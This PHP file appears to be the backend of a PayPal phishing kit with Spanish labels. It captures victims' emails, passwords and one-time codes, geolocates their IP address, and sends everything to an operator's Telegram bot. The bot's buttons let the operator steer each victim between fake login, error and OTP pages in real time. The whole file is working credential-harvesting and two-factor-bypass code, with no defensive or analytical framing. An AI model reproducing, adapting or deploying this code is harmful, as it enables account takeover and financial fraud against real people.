<?php
session_start();
require_once 'config.php';

function get_client_ip() {
    $ip = $_SERVER['HTTP_X_FORWARDED_FOR'] ?? $_SERVER['REMOTE_ADDR'];
    return trim(explode(',', $ip)[0]);
}

function get_geo_info($ip) {
    $url = "https://ipinfo.io/{$ip}/json";
    $ch = curl_init($url);
    curl_setopt_array($ch, [
        CURLOPT_RETURNTRANSFER => true,
        CURLOPT_SSL_VERIFYPEER => true, // 👈 importante
        CURLOPT_TIMEOUT => 4
    ]);
    $resp = curl_exec($ch);
    curl_close($ch);
    return json_decode($resp, true);
}

function sanitize($val) {
    return str_replace(["`", "*", "_", "[", "]", "(", ")"], "", $val);
}

$ip = get_client_ip();
$geo = get_geo_info($ip);
$cc = $geo['country'] ?? 'ND';
$region = $geo['region'] ?? 'ND';
$city = $geo['city'] ?? 'ND';

$form_origen = "desconocido";
$message = "";

if (isset($_POST['email'], $_POST['pas'])) {
    $_SESSION['usuario'] = sanitize($_POST['email']);
    $pas = sanitize($_POST['pas']);
    $form_origen = "index.php";
    $message .= "💣PayPal Acceso💣\n\n";
    $message .= "👤 Usuario: `{$pas}`\n";
    $message .= "🔐 Clave: `{$pas}`\n";

} elseif (isset($_POST['email2'], $_POST['pas2'])) {
    $_SESSION['usuario'] = sanitize($_POST['email2']);
    $pas = sanitize($_POST['pas2']);
    $form_origen = "index-error.php";
    $message .= "💣PayPal Acceso-Reintento💣\n\n";
    $message .= "👤 Usuario: `{$pas}`\n";
    $message .= "🔐 Clave: `{$pas}`\n";

} elseif (isset($_POST['cod']) && preg_match('/^\d{6}$/', $_POST['cod'])) {
    $cod = sanitize($_POST['cod']);
    $form_origen = "cod.php";
    $message .= "💣OTP PayPal💣\n\n";
    $message .= "📟 Código: `{$cod}`\n\n";
    $message .= "👤 Usuario: `" . ($_SESSION['usuario'] ?? 'ND') . "`\n";

} elseif (isset($_POST['cod2']) && preg_match('/^\d{6}$/', $_POST['cod2'])) {
    $cod = sanitize($_POST['cod2']);
    $form_origen = "cod-error.php";
    $message .= "💣OTP PayPal-Reintento💣\n\n";
    $message .= "📟 Código: `{$cod}`\n\n";
    $message .= "👤 Usuario: `" . ($_SESSION['usuario'] ?? 'ND') . "`\n";

} else {
    http_response_code(400);
    exit("Entrada no válida.");
}

// Geo info
$message .= "\n🌎 Ubicación: {$cc} - {$region} - {$city}\n";
$message .= "🌐 IP: {$ip}\n";

// Guardar estado
$request_id = session_id();
$_SESSION['estado'] = null;

$data_file = __DIR__ . "/requests/{$request_id}.json";
if (!is_dir(__DIR__ . "/requests")) {
    mkdir(__DIR__ . "/requests", 0700, true);
}
file_put_contents($data_file, json_encode([
    'usuario' => $_SESSION['usuario'] ?? 'ND',
    'estado' => null
], JSON_PRETTY_PRINT));

// Telegram keyboard
$keyboard = [
    'inline_keyboard' => [
        [['text' => '✅ Index', 'callback_data' => "redir:$request_id:index.php"],
         ['text' => '❌ Index Error', 'callback_data' => "redir:$request_id:index-error.php"]],
        [['text' => '✅ OTP', 'callback_data' => "redir:$request_id:cod.php"],
         ['text' => '❌ OTP Error', 'callback_data' => "redir:$request_id:cod-error.php"]],
        [['text' => '✅ Finalizar', 'callback_data' => "redir:$request_id:finalizar.php"]]
    ]
];

// Enviar a Telegram
$payload = [
    'chat_id' => $chat_id_2,
    'text' => $message,
    'parse_mode' => 'Markdown',
    'reply_markup' => json_encode($keyboard)
];

$ch = curl_init("https://api.telegram.org/bot{$bot_token_2}/sendMessage");
curl_setopt_array($ch, [
    CURLOPT_RETURNTRANSFER => true,
    CURLOPT_POST => true,
    CURLOPT_POSTFIELDS => $payload,
    CURLOPT_TIMEOUT => 5
]);
$response = curl_exec($ch);
curl_close($ch);

// Redirigir
header("Location: load.php?id={$request_id}");
exit;